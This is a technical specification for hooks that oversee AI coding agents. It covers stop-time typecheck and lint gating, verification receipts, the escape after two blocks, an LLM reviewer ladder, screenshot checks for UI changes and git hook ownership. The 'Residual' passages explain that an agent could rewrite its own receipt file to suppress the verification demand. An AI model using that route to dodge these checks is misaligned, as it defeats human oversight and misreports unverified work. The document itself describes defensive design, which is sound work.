- **Worktree behavior:** the log lives under the canonical root regardless of which worktree the session ran in, so worktree cleanup does not destroy it, and concurrent worktrees each keep their own log. The directory is in `SURFACE_PLAN_STATE_EXCLUDES`, so `git status` stays clean on an attached repo. The disk janitor's `context-logs` scope prunes logs whose branch is gone and whose log mtime is older than 14 days (mtime is the proxy — how long the branch has been gone is not recorded); the scope runs in both nightly LaunchAgents (report and apply).
- **Return:** no stdout needed; file write is the side effect
- **Codex Stop (spec 072 U8):** skips the rewrite when the transcript and this branch's log are exactly as its last write left them (stat recorded under `<TRELLIS_HOME or ~/.trellis>/state/context-log/`, keyed by worktree plus branch hash); a missing transcript, record or stat always writes.
- **Exit:** never blocks

### post-compact-context
- **Event:** `SessionStart` (source: `compact` when provided), through `session-start`
- **Injects:** the branch and open todos from this checkout's per-branch log, the last two user asks and assistant messages from the session transcript, then the task summary. Asks include their recorded UTC time when available. Consecutive duplicates count once. The shared `_SCL_REDACT` filter runs before clipping. Long asks keep the first 1,200 and last 400 characters. Replies keep the first 1,200 and last 300.
- **Selection:** queued prompts and picture prompts count. Only message kinds that a person writes count, so a kind added later by Claude Code or Codex is left out until it is listed. The reader also excludes scheduled prompts, hook feedback and messages consisting entirely of terminal relays, and does not read reasons typed when refusing a tool call. It keeps the user's own words around a relay.
- **Fallback:** the log uses the same path and symlink checks as `session-context`. An unavailable transcript, a symlink in its path or a failed transcript filter falls back to saved messages, which can come from another session on the branch. Both paths omit “Files touched”.
- **Subagents:** nothing. Claude marks them with `agent_id`; Codex by the first transcript row.
- **Return:** `{ "additionalContext": "<the text above>" }`
- **Exit:** never blocks

---

## Tier 2 — heavy-gated (wrap-up)

Goal: catch "claims done but isn't" before the turn ends. Runs exactly once per stop event, guarded against infinite loops.

### stop-verify
- **Event:** `Stop`. The harness runs it; it is not a command. Run by hand from a project's hook folder it checks nothing and says so.
- **Implementation:** Claude and Codex keep their registered `stop-verify.sh` paths and load the same `lib/stop-verify-core.sh`. From 1.12.0 the native Stop dispatcher makes the same decision in process and does not run these scripts; they serve hosts without a native program and the tests that compare both. Only `ui-verify` still runs from verified release bytes, and only for a project with a hook `config.sh`.
- **Guard:** if `$stop_hook_active == true`, exit 0 immediately. Attachment checks run even on a clean tree.
- **Runs, in order:**
  0. **Attachment checks** — check for Husky displacing the managed dispatcher before verdict reuse and after typecheck and lint jobs finish or fail. A local `core.hooksPath` ending in `.husky` or `.husky/_` (including a trailing slash) blocks once per harness session and checkout. Report it to the owner. Do not repair it or push. Later Stops give a short reminder and run normal checks, including on Pi continuations. Stop uses its existing session key and state directory and falls back to a reminder when it cannot record the block. Seeing the restored dispatcher clears all sessions’ markers for that checkout. Markers older than 30 days expire during cleanup, so a long-running session may be asked to report again. Stop never changes Git config.
  1. **TodoWrite check** — if any task is `in_progress` or `pending`, block. Claude must complete, defer with reason, or abandon with reason. This is the receipts-required enforcement point. Each harness checks its own todo file first (`.claude/todos.json` for Claude, `.codex/todos.json` for Codex, `.pi/todos.json` for Pi, `.agents/todos.json` for antigravity) and falls back to `.claude/todos.json` only when its own file is absent; an explicit `TODOS_FILE` overrides all.
  2. **Typecheck** — use `tsc --noEmit` after the selected compiler lists a project confined to one package. The inventory includes inherited configuration and imports. Prefer the nearest installed binary and defer when the package scope cannot be established. Run installed mypy on changed Python files when its config leaves target selection open. Run Go vet for one changed package. Changes in multiple Go packages or to a module manifest defer `Go vet and golangci-lint` when `golangci-lint` is on `PATH` and `typecheck (go vet)` otherwise.
  3. **Lint** — run Ruff on changed Python files and golangci-lint for one changed Go package. ESLint, oxlint and Biome run in the selected package; one that is configured but not installed is named and blocks as a missing tool. Defer `cargo check` and Clippy because they compile build scripts and procedural macros. Stop names both with `cargo test` when it finds a `Cargo.toml`.
  4. **Test** — never runs at Stop; the push gate runs the tests. Each detected suite is named in one visible line, `stop-verify: tests deferred to the push gate, not run at Stop: …`: a package `test` script, `pytest` when the package has explicit pytest configuration (`pytest.ini`, `.pytest.ini`, `tox.ini`, `setup.cfg`, `pyproject.toml`) or a `conftest.py`, `Python tests (runner unspecified)` when only `test_*.py`/`*_test.py` files are present (a test-file listing Git cannot produce is named as unavailable), `cargo test` for a crate or workspace, and `go test`. The push gate's autodetection covers the same suites (a Cargo crate or workspace through `cargo test --workspace --locked` against a tracked `Cargo.lock`) and reports `Tests: partial` or `Tests: not run`, naming each detected suite its command did not run. JS workspace roots (any `pnpm-workspace.yaml`, npm/yarn workspaces, lerna, nx, turbo, rush) also defer TypeScript and JS lint, which would fan out across members.
- **Worktree and deferral** — Stop uses the active linked checkout, including a detached one, and scopes checks using dirty paths and paths committed during the turn, read NUL-delimited so Unicode, spaces and a leading hyphen stay whole. A path no check can take (one holding a newline), changes spanning separate manifests, and a confirmed non-Git directory defer every check to the gate; a repository Git cannot read still blocks. An absent, empty, relative or non-string event `cwd` means the harness's working directory. A `cwd` below its checkout's top, existing or deleted (a deleted one through its nearest existing directory), binds there only when no registered worktree lies between that top and the `cwd`. Stop refuses a worktree that was deleted or lost its `.git` marker. Stop consults the registered repository when Git finds no checkout or discovers an unrelated enclosure. Stop refuses an unresolved registered lane or an unavailable inventory. The shell verifier also refuses a checkout whose root ends in a newline. Git's NUL-delimited inventory is read without a substitute separator. Relative worktree metadata resolves from its own entry. The native dispatcher refuses a caller working directory that is gone or not UTF-8 before any member runs. A deleted Python or Go file that leaves its package unrepresentable defers mypy or Go. A deleted nested project manifest (`package.json`, `go.mod`, `pyproject.toml`, `pytest.ini`, `Cargo.toml`) defers every check, since its files would fall into the enclosing package; deleting a root manifest falls through to the check-config rule and blocks. `requirements*.txt`, `constraints*.txt`, any `.txt` under a `requirements*/` or `constraints*/` directory, and `CMakeLists.txt` count as build inputs, not docs.
- **Stop execution boundary** — Stop dispatches no test suite or Cargo build and does not synchronize the Python environment (a missing `mypy` defers when `uv.lock` or `pdm.lock` is present, and blocks as a missing tool otherwise). Static checks can load executable configuration such as ESLint flat configs or mypy plugins. Stop launchers give their children `DOCKER_HOST=unix:///nonexistent/docker.sock` with `DOCKER_CONTEXT` and `CONTAINER_HOST` unset. A deferral appears in the Stop output, including as `systemMessage` in native success documents, and prevents creation or reuse of a full Stop pass receipt. Checks that ran still have their execution receipts.
- **Host fast suite** — `projects.<root>.stop_checks.fast` in `<TRELLIS_HOME or ~/.trellis>/config.json` is retired: Stop never runs it. When it is set and trusted, Stop names it as retired and writes no pass receipt; the push gate reads only tracked commands, so its coverage must come from a tracked `PROCESS_GATE_TEST_CMD`. The key is the physical main checkout, so linked worktrees share it. The config file must be regular, owned by the hook's effective uid, and mode 0600 or stricter, in a directory with no group or other write access; malformed or untrusted config is reported. Nothing in the checkout can set it. Trellis doctor reports configured or ignored values. Pre-push and merge gates use their own configurations.
- **Concurrency (spec 072 U8):** steps 2–3 are planned first and then run concurrently. The first failure in the order above blocks, with the same reason and slicing as a sequential run; checks still running at that point are signalled with their descendants and reaped, so none outlives the hook.
- **Pass reuse (spec 072 U8):** after planning checks, a later Stop reuses typecheck and lint results when a pass receipt in `<TRELLIS_HOME or ~/.trellis>/state/stop-receipts/<worktree hash>.<harness>` (directory 0700, file 0600) matches the reuse key exactly. The key binds: the tree fingerprint (HEAD, index, tracked and untracked content, as for the receipt trigger); each planned command and its directory; the closure of every planned program; the whole exported environment, harness and agent variables (`CLAUDE_CODE_*`, `CODEX_*`, `HC_*`, `SSH_AUTH_SOCK`, …) included, since any check may read any variable — only `PWD`, `OLDPWD` and `_` are left out, because each check's `cd` and exec overwrite them from directories and commands already in the key (so a new harness session reruns once); every git-ignored input, walked recursively by lstat identity (`git status --ignored=matching` lists them, so `.env`, generated code, `node_modules` and `.venv` count at any depth); `.trellis.json`; and the hook files. Every planned program, and the interpreter named by a `#!` program, must be physically inside the worktree (`node_modules/.bin`, `.venv`, both covered above) or a native Mach-O/ELF binary recognised by its magic number and listed as an interpreter (node, nodejs, python*, perl*). Stop plans no package-manager check, and a package manager, launcher (`npm`, `pnpm`, `npx`, `pnpx`, `bunx`, `dlx`, `yarn`, `corepack`, `bun`, `deno`) or Rust or Go toolchain as any word of a check refuses reuse. A shell-form check with an operator, expansion or redirection refuses. A worktree script that execs a bare program (pnpm's `node_modules/.bin` wrappers end in `exec node …`) or starts a line with a bare interpreter has each one resolved on `PATH`; it must be native or in the worktree and its identity is bound (or its absence), so replacing `node` in place reruns. Anything else outside the worktree — `npx`, `yarn`, a global console script, a version-manager shim, executable text without `#!` — runs code the key cannot see, so that Stop never reuses. Nothing is skipped by name: caches (`__pycache__`, `.mypy_cache`, `.ruff_cache`) are bound like any input, so a run that rewrites them earns no receipt until they settle; `.pytest_cache`, which `--lf` reads and pytest rewrites with the same bytes every run, is bound by content; vitest's `.vite/vitest/<hash>/results.json`, rewritten with fresh durations every run, is bound by its version, sorted file list and each file's `failed` flag (durations only order files), and any other shape refuses reuse. An ignored symlink is bound by its text and the physical path its whole chain resolves to, which must be inside the worktree (not `.git/`), inside one release payload (`<TRELLIS_HOME>/releases/<version>/payload`, where `.trellis/runtime` points and the hooks themselves run from; this binds the realpath, the version and the sha256 of that release's `release.json`, and anything else under TRELLIS_HOME or a release with no `release.json` is refused), or a native binary such as a `.venv`'s python, whose identity is then bound. A dangling link, any other target, an unreadable entry, or more than 300000 ignored entries means no reuse. A receipt is written only when every check exits 0 and the full key reads the same after the run as before it, so nothing a check or another process changed mid-run is ever certified; failures are never recorded. The first reuse for a harness, session, tree and pass-receipt key adds "checks reused, not re-run" with the receipt to the advisory and persists an owner-only `0600` `reuse-advised.<harness>.<session>` marker beside `last-verified.json`; repeat Stops on the exact same observation still validate the receipt and record `last-verified.json` while suppressing duplicate presentation. A receipt with the wrong owner, group/other bits, a symlink, extra links or another key is a miss. Same-user forgery is the accepted residual: that user can already edit the hook, and the merge gate never reads a receipt. The spec 045 executed-verification receipts are unchanged: they record each execution and are never a cache, and a reused Stop records none.
- **Receipt (P37, every harness):** `stop-verify` records the receipt itself: checks it ran and passed on this Stop, or `<git-dir>/trellis-local/last-verified.json` (0600 in a 0700 directory) matching the tree. That file holds a verified record only when every planned check passed, nothing was deferred, and the tree held still through a full run, never for a `stop_checks.fast` run. Only a verified record matches: one that carries `unverified` or `deferred` never does, whatever its `checks_run`. Claude, Codex, Pi and the antigravity harness use the same rule. Chat text is never read. Report the command, exit code and diff to the user in prose.
- **Deferral is not failure (option A, 2026-12-08):** a test suite, a check that runs project build code (`cargo check`, Clippy) and a check Stop cannot bound to the lane's changes (the scope deferrals above) are deferred to the push gate by design. When every check that ran at Stop passed and the only gap is a deferral, the Stop passes only after `last-verified.json` is actually written (or staged and published by the native T30 coordinator). If the deferred record cannot be staged or published, Stop stays blocked as `receipts` rather than dropping the push-gate requirement or claiming a receipt. On success, its advisory names each deferral and says completion is unverified until the push gate passes — or, when local Git metadata confirms zero configured remotes, directs running the relevant project checks locally now and reporting command, result, and nonzero test count for test suites while retaining the future push-gate obligation if a remote is added later. It writes `last-verified.json` as an unverified receipt in the no-checks shape: `checks_run: 0`, no commands, `"unverified": "deferred to the push gate"`, `"deferred"` listing the deferred checks, and `"tree_clean"` (true when the Stop saw no uncommitted change, so the record speaks for the head commit). A deferral never writes, reuses or matches a Stop pass receipt or a verified record. Still blocking as `receipts`: a missing tool, dependencies not installed, a configured check that cannot run, the retired `stop_checks.fast` override, a deferred receipt that cannot be staged or published, and commits since a recorded Stop that could not be inspected when nothing else was deferred and no check ran (the no-checks rule below). The native T30 coordinator validates a staged record against the same four shapes (verified, no checks, deferred, escaped) before publishing it, refuses any other, rejects a claimed unverified receipt without a staged record, and denies the Stop when publishing an escaped or deferred record fails.
- **No checks configured (owner ruling 2026-12-07):** a code change in a repository where `stop-verify` plans no check does not block. It writes `last-verified.json` with `checks_run: 0` and `"unverified": "no checks configured"`, and passes with the advisory that completion is unverified — reporting `receipt recorded as unverified` only when the write/publication actually succeeded and `no receipt recorded` otherwise. That record never counts as verification. The Stop still blocks as `receipts` when checks are configured but cannot run (dependencies not installed, a tool missing), when the run was scoped to a subtree with no checks of its own, or when the turn edited a tracked check configuration file (`package.json`, `pyproject.toml`, `Cargo.toml`, `go.mod`, `tsconfig*.json`, lint configs, `.trellis.json` and the other files `stop-verify` reads) or committed one.
- **Block condition:** any step fails OR todos are open
- **Two-block escape (B-ESC):** blocks are counted per changed file set in `.claude/.fail-counter` (`.codex/` for Codex, `.pi/` for Pi, `.agents/` for antigravity). The first block on a set blocks. The second consecutive block on the same set lets the Stop through with an advisory that repeats the block reason and says the work is unverified, and writes `last-verified.json` in the no-checks shape with `"unverified": "escaped after 2 blocks"`, `"block_reason"` (the block text, cut at 4000 characters) and `"tree_clean"`. That record never matches as a pass: a later Stop with no change passes again with an advisory that repeats it (receipt trigger below), and one after a change runs the checks again and, while they still fail, escapes again. The push gate refuses a head it speaks for (see the pre-push Stop escape guard). A block because no check failed but nothing verified the change (a missing tool, say) never counts toward the escape of a failed check and sets the count of failed checks back to 0, so the first failed check after it always blocks. TodoWrite and attachment-check refusals never escape and keep the "re-read top-down" escalation, and so does a Stop that cannot record the escape (unreadable change set, no fingerprint, failed write). A different file set resets the count; a passing Stop removes the counter.
- **Receipt trigger (N-TB, 1.7.0):** Stop compares HEAD and the tree with its last recorded decision, `last-verified.json`; there is no prompt baseline, nonce or carry. The fingerprint covers HEAD, the index, and the content of every changed or untracked non-ignored path (including tracked files hidden by Git's assume-unchanged or skip-worktree flags, inspected through a private index copy). It is incremental: `fp-cache` in `<TRELLIS_HOME or ~/.trellis>/state/stop-verify/<worktree hash>/` (0700) keeps each dirty file's blob id under its lstat identity (device, inode, mode, size, mtime, ctime), so only files that changed since the last fingerprint are re-read; an entry is cached only once its mtime and ctime are over two seconds old, and the hash equals an uncached one. When the record's fingerprint equals the tree now: a record stamped unverified (no checks, deferred, escaped) passes again, emitting its unverified advisory once per harness, session, tree fingerprint and unverified result (persisting an owner-only `0600` `unverified-advised.<harness>.<session>` marker beside the shared worktree-wide `last-verified.json`) and passing quietly on later Stops with the same observation while keeping `last-verified.json`, other harnesses' first warnings, and the push-gate obligation unchanged; a deferred reminder names the exact deferred checks and distinguishes a clean matching HEAD (which the push gate satisfies by running and passing those checks) from a dirty tree (which still needs to be committed before the push gate binds it), while an escaped record keeps stating that the push gate refuses the head until Stop verifies it; a verified record goes through pass reuse above. Otherwise the paths committed since the record's HEAD join the changed set, so a commit that left the tree clean is checked and docs-only commits keep the doc-only skip. When the record's HEAD is not an ancestor of HEAD now (reset, rebase, another branch), when the record exists but cannot be trusted (corrupt, symlinked, wrong owner or mode), or when there is no record and HEAD has any commit, those commits are unknown: they count as code, checks run on the uncommitted changes, and the checks for committed paths are deferred to the push gate, which the deferred record then holds to them. Only a repository with no commit and no record has no committed range. Attachment and TodoWrite refusals still run first. The Pi completion uses the same rule; the fingerprint covers the shared worktree, not an edit's author, so another session changing the checkout conservatively triggers checks.
- **Residual (accepted, N-TB):** `last-verified.json` is an ordinary file owned by the agent's own user. An agent that deliberately rewrites it with the current fingerprint can suppress the receipt demand; the 0600 mode in a 0700 directory stops only accidental or lazy tampering. The demand is a nudge, and real verification stays in the pre-push and merge gates. An edit that is exactly reverted reads as unchanged, because the check compares end states. A repository with no checks configured and no record (the file absent, not untrusted) passes its first clean Stop with the no-checks record. Guard 2 leaves hook state out of its status, as the fingerprint does.
- **Error slicing on failure:**
  - Typecheck / lint output → **first 30 lines** (compile errors are at the top; the rest is cascade noise)
- **Return on block:** `{ "decision": "block", "reason": "<step name>: <sliced output>" }`
- **Return on pass:** exit 0, no output (an advisory when checks were reused, deferred or unavailable)
- **Budget:** 90s soft cap for typecheck and lint; tests run at the push gate.
- **Subtree scoping:** if every changed non-doc file in the turn sits under one subdirectory that carries its own manifest (`package.json`, `go.mod`, `pyproject.toml`, `pytest.ini` or `Cargo.toml`), the hook `cd`s into that subtree before steps 2-3. Cuts wall time + noise on monorepos. Changes spanning separate manifests (including the root) defer every check to the gate. Escape hatch: `PROCESS_GATE_FORCE_ROOT=1` always plans at the root, where workspace roots still defer.

### ui-verify
- **Event:** `Stop`
- **Guard:** only JSON Boolean `stop_hook_active: true` reenters; strings never bypass verification. Then runs only when the turn's diff touches UI files (project-configured glob — typical: `**/*.{tsx,jsx,vue,svelte,html,css}`)
- **Runs:**
  1. Checks dev server is reachable on configured port. If not, starts it via the `monitor` tool and waits for ready signal (configured regex in stdout, e.g., `ready in \d+ms`).
  2. Takes a screenshot of the affected route(s). Preferred path: computer-use MCP `screenshot` after navigating the user's browser. Fallback path: headless Playwright (`npx playwright screenshot <url> <out>`).
  3. Attaches screenshot path to the response.
- **Block condition:** dev server fails to start, OR screenshot path is empty, OR Claude claimed a UI change without running this hook
- **Return on block:** `{ "decision": "block", "reason": "UI-visible change requires visual verification. <specific failure>" }`
- **Design choice (parked for Phase 2):** fallback policy — do we require computer-use when available and only fall back to Playwright if the user's browser is unreachable, or always prefer Playwright for determinism? Start with: prefer computer-use (matches the "verify what the user sees"), fall back to Playwright silently.

---

## Realized cores — reviewer ladder & ui-verify decision core

This section is the **authoritative implementation interface** for the reusable
reviewer ladder and the Tier-2 `ui-verify` gate: where the
prose above describes intent, the contracts here describe what the shipped
`core-rules/hooks/lib/*.sh` cores actually do. Where they differ, the cores win — the
differences are deliberate and called out inline. Framing convention: every core emits
**exactly one newline-terminated line of JSON**, machine-readable and byte-stable; the
core never decides block/allow. The **caller** maps the payload to its own `emit_block`:
Claude Stop exits 2, Codex Stop exits 0.

### Reviewer ladder (`lib/code-reviewer.sh`)

The realized reviewer is **not** an Agent-tool
dispatch; it is a three-rung ladder that emits one findings line and lets the caller
gate. Resolution order, first that applies wins:

1. **Rung 1 — operator or pi resolver override (`$CODE_REVIEWER_CMD`).** If set
   and resolvable on `PATH` (`command -v`), it is `exec`'d with the untouched
   stdin on fd 0. That command then owns the contract (its own stdout + exit).
   Pi workflows supply the live non-Anthropic reviewer command here via the role resolver when needed;
   unset on Claude Code/Codex → fall through, while unset on pi → skip the
   model rung and use rung 3.
2. **Rung 2 — Claude Code/Codex LLM review (`claude -p`).** This rung is
   available only to those harnesses and is skipped if `claude` is absent or
   the fork-bomb sentinel is set (see below). Pi MUST NOT enter it; pi review uses rung 1 via workflows/subagents. The
   verified invocation is:
   `claude -p --max-turns 1 --output-format text --model <haiku|opus> --effort <xhigh|medium> --tools Read --max-budget-usd <0.50|1.00> "<prompt>"`
   with the JSON envelope piped on stdin, wrapped in a **perl-alarm
   portable-timeout shim** because GNU `timeout` (and `gtimeout`) is absent on
   macOS. The single canonical source for the runtime prompt is the heredoc in
   `core-rules/hooks/lib/code-reviewer.sh`. Output is normalized (jq-strict,
   with a jq-less tolerant fallback) to one compact `{"findings":[…]}` line.
   `review_route` sizes the payload diff: at most 5 file sections and 400
   added+deleted hunk lines (`REVIEW_HAIKU_MAX_FILES` / `REVIEW_HAIKU_MAX_LINES`)
   routes to Haiku xhigh, anything larger to Opus medium. Per the model-routing
   rule, Haiku xhigh suits bounded units (about Opus low's quality at a quarter
   of its cost) and Opus medium suits review that needs cross-file judgement.
   The size is the payload's, so a small delta re-review routes to Haiku.
   A non-empty payload with no file sections (one it cannot size) and a
   failed route both go to Opus medium.
   The budget cap is $0.50 for Haiku and $1.00 for Opus: Opus medium on a
   payload near the 200000-byte cap costs about $0.45-0.65, and a run that
   hits the cap fails as `error_max_budget_usd` after it has been billed.
   Any failure — `claude` nonzero, timeout (perl-alarm exit 142), perl missing,
   parse failure, multi-value or unparseable output — falls through to rung 3.
3. **Rung 3 — deterministic regex fallback.** A pure, side-effect-free scan of
   the raw unified diff. Findings carry `file=""`, `line=0`, `confidence=0.9`
   (a regex scan has no reliable file/line). This is the unit-testable core for
   the bats suite.

**stdin contract:** read once (single-shot), EITHER a JSON envelope
`{diff, …}` (jq present and `.diff` non-null → that string is the diff under review; other
keys pass to the reviewer as context) OR — if not valid JSON, or jq absent — the entire
stdin treated as a raw unified diff.

**stdout contract:** exactly one line —
`{"findings":[{"severity":"critical|important|minor","file":"path","line":N,"msg":"short","confidence":0.0-1.0}]}`
— or `{"findings":[]}` when nothing is found. `confidence` is **optional / back-compat:
absent is treated as `1.0` by the caller**. Uniform single-`\n` framing across all three
rungs. Built-in LLM success carries `"status":"completed"`; any rung-2 route that fails
or is unavailable (pi absent or failing inside an hc terminal, claude absent or failing outside)
carries `"status":"degraded"` with the deterministic fallback findings. A missing status
counts as completed only for a rung-1 operator override (legacy); otherwise the caller
treats it as incomplete and mints no review marker. Only the recursion-guarded nested run
emits a bare envelope, and the Stop hooks exit on that sentinel before invoking the ladder.

**fail-OPEN on infra vs fail-CLOSED on a real finding.** Every infrastructure failure
(no jq, no eligible reviewer command, timeout, SIGPIPE, unparseable LLM output)
degrades to `{"status":"degraded","findings":[]}` and **exit 0 — never blocks on infra**. Conversely, a
successfully parsed finding with `severity=="critical"` is the one path that makes the
**caller** block (Claude Stop exits 2; Codex Stop exits 0 with block JSON). Severity is
case-insensitive and `blocker` maps to `critical`; `important` and `minor` are advisory.
An unrecognised severity is a malformed, unreviewed result and never earns a review marker;
a critical in the same envelope still blocks before the malformed result is handled.
The same holds for envelope shape: a parseable critical blocks under an unrecognised status,
in a findings object instead of an array, or in a later JSON value.
`critical` is reserved for **exactly three classes**: (1) a security hole introduced
by the diff, (2) data loss, (3) a broken build. Everything else is `important` or
`minor`.

**Fork-bomb sentinel `TRELLIS_REVIEW_IN_PROGRESS`.** The Claude-only rung 2
spawns a child `claude` turn, whose own Stop hook would otherwise re-fire the
reviewer — recursively. The usual `stop_hook_active` guard does **not** help
here: it is `false` in the `claude -p` child, since that child is a fresh,
separate session, not a re-entrant stop. So the reviewer **exports
`TRELLIS_REVIEW_IN_PROGRESS=1` before the `claude` call** and the Stop-side hook
checks it; on entry, if the sentinel is `1`, rung 2 is skipped outright and the
ladder goes straight to rung 3. The sentinel is the only recursion guard on this
Claude-only path.

### ui-verify decision core (`lib/ui-verify-core.sh`)

Refines `ui-verify`. The realized core **ignores stdin** and decides from git state +
project `.trellis.json` `ui_verify` settings + env, not from the hook envelope (reading
stdin in a sourced lib would hang). It emits one line —
`{"verdict":"skip|advisory|block|pass","reason":"…","artifacts":["…"]}` — and the
caller maps `verdict=="block"` to its own `emit_block` (Claude Stop exits 2;
Codex Stop exits 0 with block JSON). `artifacts` is `[]` except on `pass`, where it holds
the captured screenshot path(s) (1 for the server path, up to 3 for static `.html`
captures). The core itself always exits 0.

Committed UI paths come from the same record: the wrappers diff `last-verified.json`'s HEAD
to HEAD and the core adds those paths to the current worktree's. With no record, only the
worktree is inspected. A record whose HEAD is not an ancestor of HEAD makes the committed
range unknown, which is an advisory rather than a silent skip. On the shell routes stop-verify runs before ui-verify and may already have replaced the record, so a UI change committed in the same Stop window can be missed there (accepted; the native batch reads the record before it publishes).

**Presentation deduplication:** both `ui-verify.sh` wrappers (covering Claude, Codex, Pi and antigravity, including Pi's `agent_before_settle` and `agent_settled` sequence) always run `ui_verify_decision` and never suppress a `block`. For unchanged `advisory` and `pass` observations they deduplicate user presentation per harness, session, tree fingerprint, check and result via an owner-only `0600` `ui-advised.<harness>.<session>` marker beside `last-verified.json`, preserving the first notice and surfacing any tree change, verdict change, or refusal immediately. `.claude/screenshots` is excluded from hook-state fingerprinting so captured artifacts do not churn the tree fingerprint.

**Project settings** live in the `ui_verify` object of the project's tracked
`.trellis.json`. Native hook entries run under `env -i` with a fixed allowlist that
excludes `UI_*` environment variables. The hook accepts a regular file matching the
current checkout's HEAD blob and validates one JSON document with the registry rules.
If the manifest is untracked, modified, symlinked or invalid, the hook uses the
defaults and any explicit environment overrides. When verification applies, the
hook warns only if it can read a top-level `ui_verify` key from the ignored regular
file. A failed capture still blocks.

- `port`: integer `1..65535` (default `3000`)
- `path`: `/`-prefixed route with no whitespace (default `"/"`)
- `static` defaults to `false` (server only). Commit `"ui_verify": {"static": "auto"}`
  to capture changed HTML when the dev server is unreachable. Set `static` to `true`
  to skip the server probe and capture static pages directly. Both modes select up
  to three existing `.html` files in sorted order, using canonical paths inside
  the project and excluding `.git/`.
- `exclude`: array of unique non-empty glob strings (e.g. `["dist/**", "docs/artifacts/**"]`)
  filtered out of the changed UI set before presence gating and static selection.

**Static capture** requires Node, Chromium and an installed non-project
`playwright` or `@playwright/test` module (never loaded from the project
worktree) in addition to the Playwright CLI probe. The built-in
driver renders each `file://` target in an offline browser context with JavaScript
and service workers disabled. It intercepts requests on a synthetic origin, serves
only regular files whose real paths stay under the page's own directory inside
the project, and blocks network and direct filesystem access. Assets from parent
directories, external URLs and symlinks out of that tree will be missing. Use
server mode for pages that need scripts or shared assets.

The hook selects pages from the full sorted set of raw Git names. It escapes names
for display and limits the changed-file list to 50 entries. Both capture modes check
that the screenshot directory resolves inside the project before writing. A valid
artifact is a nonempty, single-link regular file inside the project.

Decision table (first matching row wins):

| Condition | Verdict |
|---|---|
| Invalid `UI_REGEX` | `advisory` |
| Commits since the last recorded Stop unknown, and no visible UI worktree change | `advisory` |
| No non-excluded UI files changed (worktree, and commits since the last recorded Stop) | `skip` |
| UI changed, but **no** visual tool available (`UI_SHOT_CMD` unset and `npx --no-install playwright` not found) | `advisory` |
| Cannot safely create a screenshot inside the project root | `advisory` |
| UI changed, tool present, `static != true`, dev server up: screenshot timed out (142) / exit 0 and valid artifact / nonzero exit or missing/invalid artifact | `advisory` / `pass` / `block` |
| Static capture selected, Playwright CLI detected but Node or the browser driver module unavailable | `advisory` |
| UI changed, tool present, `static != false` (server down or `static: true`), existing in-root `.html` files found (up to 3 sorted): timed out (142) / every page exits 0 with valid artifact / any nonzero exit or missing/invalid artifact | `advisory` / `pass` / `block` |
| UI changed, tool present, static `.html` targets all refused as symlink escapes outside the project root | `advisory` |
| UI changed, tool present, dev server not reachable (or `static: true`) and no eligible `.html` files (e.g. CSS-only) | `advisory` |

The narrow `block` surface is the key refinement over the Tier-2 prose:

- **`block` fires only when a visual tool IS present and an eligible target (reachable dev
  server or in-root static `.html` page) was attempted, yet the capture exited nonzero or produced no valid artifact.**
  "Tool can't be attempted" is never a block.
- **Server-down with no eligible static `.html` pages is `advisory`, not `block`** — an
  intentional divergence from the old `ui-verify.sh`, which blocked on server-down. "Could
  not attempt verification" fails open; only "attempted and failed or produced no verified artifact" gates.
- **There is no "claimed a UI change without running the hook" detection.** Because the
  core decides from git state rather than from a stdin claim, that third block condition
  from the prose above does not exist in the realized core.

**Env overrides (for local wrappers/tests; `.trellis.json` `ui_verify` is the durable
per-project surface):** `UI_REGEX` (case-insensitive POSIX extended regular expression, default
`\.(tsx|jsx|vue|svelte|html|css)$`), `UI_PORT` (overrides `ui_verify.port`), `UI_PATH`
(overrides `ui_verify.path`), `UI_STATIC` (overrides `ui_verify.static`), `UI_SHOT_CMD`
(trusted override receiving `<url> <out>`, reported as `custom`), `UI_VERIFY_TIMEOUT`
(bounded-probe wall-clock seconds, default `20`), and the
`CODEX_PROJECT_DIR` / `CLAUDE_PROJECT_DIR` / `$PWD` project-dir fallback chain.
An operator-supplied `UI_SHOT_CMD` replaces the built-in driver. Only use it for
static captures if it independently disables scripts, denies network access and
restricts file reads to the page's directory tree. For server-only sessions on a
host with Chrome/Chromium installed but no Playwright CLI, `scripts/ui-shot-chrome.sh`
is an opt-in pilot adapter (`UI_SHOT_CMD=/path/to/scripts/ui-shot-chrome.sh`) that
accepts only `http://` loopback targets (`localhost`, `127.0.0.1`, `[::1]`), rejects
`file://` and non-loopback URLs, and runs headless Chrome with a fresh disposable
profile and no remote debugging port.

---

## Tier 3 — git-boundary (portable clone-local dispatcher)

Goal: last-line defense. If a tier-1 or tier-2 hook misfired, the local git commit/push still catches it. Never the primary gate — Claude should not rely on these running. Ownership, chaining, and recovery follow `core-rules/inheritance.md` §7; this section does not establish a competing install shape.

### Hook authority and drift
- **One owner:** attachment records the prior local `core.hooksPath` and sets the clone's active path to its absolute dispatcher below `$TRELLIS_HOME/state/git-hooks/<checkout-id>/`. The dispatcher is local clone state, not a tracked project artifact, and is the sole Trellis hook owner.
- **Husky boundary:** `.husky/` remains project-owned when present, but it never carries Trellis hooks and is never the active Trellis `core.hooksPath` while attached.
- **Chaining and detach:** the dispatcher invokes an executable prior `post-checkout` hook with its original arguments and standard input before release reconciliation, and it does not hide a prior non-zero result. Detach restores the recorded prior setting only when it still matches; a changed hook configuration is a conflict and is never clobbered.
- **Doctor:** `trellis doctor` verifies that exactly one local `core.hooksPath` equals the recorded dispatcher, and reports drift — including a package installer re-clobbering the setting — as an error, on the hook-owning worktree and on every attached linked worktree of the checkout. Its messages point to `trellis doctor --fix`, never to a bare `git config` write.
- **The single repair exception (spec 055 R4.6):** `trellis doctor --fix` restores the managed path when husky's `prepare` has set it to `.husky/_`, and in no other case. It takes the checkout lock that attach and detach take (serializing it against Trellis writers, not husky), and writes only when every condition holds: every worktree `git worktree list` knows is attached, exactly one record (the worktree that owns the shared exclude block) has hooks enabled with this managed path, and every other is the `{"enabled":false}` record attach writes for a linked worktree; the local value is exactly one `.husky/_`; the managed dispatcher verifies; and the recorded previous path is `.husky/_`, or null with no hook file in `.husky/` outside `_/`. Otherwise it refuses, changes nothing, and names the failed condition and its remedy. After writing it re-reads: if the value is still exactly the one it wrote but a check failed, it restores the preflight value; any other change is reported, not restored. It prints the value before and after.
